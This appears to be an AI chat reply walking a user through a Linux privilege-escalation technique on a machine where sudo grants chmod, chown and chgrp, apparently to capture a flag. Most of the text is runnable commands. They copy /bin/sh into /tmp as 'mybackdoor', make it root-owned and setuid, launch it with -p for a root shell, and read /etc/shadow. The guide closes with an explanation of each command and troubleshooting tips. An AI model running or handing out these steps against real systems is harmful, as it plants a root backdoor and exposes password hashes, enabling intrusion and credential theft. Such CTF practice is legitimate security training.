User tomcat may run the following commands on c3cf8ea958d7:
    (root) NOPASSWD: /bin/chmod, /bin/chown, /bin/chgrp

Step-by-Step Guide
Switch to a writable directory: Navigate to a directory where you can create and modify files, such as /tmp:

bash
Copy code
cd /tmp
Copy a shell to the current directory: Use cp to make a copy of /bin/sh or /bin/dash to the current directory. Let's call it mybackdoor:

bash
Copy code
cp /bin/sh mybackdoor
Change ownership of the shell to root: Use sudo chown to make the new file (mybackdoor) owned by root:

bash
Copy code
sudo chown root:root mybackdoor
Set the setuid permission on the shell: Use sudo chmod to set the setuid bit, which will allow the program to run with the owner's (root's) privileges:

bash
Copy code
sudo chmod 4111 mybackdoor
Run the setuid shell: Execute the shell with the -p option to maintain the root privileges granted by the setuid bit:

bash
Copy code
./mybackdoor -p
Read the /etc/shadow file: Now that you have root access, you can read the /etc/shadow file to retrieve the flag:

bash
Copy code
cat /etc/shadow
What Each Command Does
cp /bin/sh mybackdoor: Copies a shell binary (e.g., sh or dash) to a location you can modify.
sudo chown root:root mybackdoor: Makes mybackdoor owned by root, so it can execute with root privileges.
sudo chmod 4111 mybackdoor: Sets the setuid bit, which ensures the program runs with the permissions of its owner (root).
./mybackdoor -p: Runs the shell in a mode that honors the setuid bit, giving you a root shell.
Troubleshooting Tips
If the shell doesn't honor the setuid bit, ensure you are using a shell like /bin/sh or /bin/dash that supports the -p flag.
If you encounter errors, double-check each step for typos, especially in commands like chmod and chown.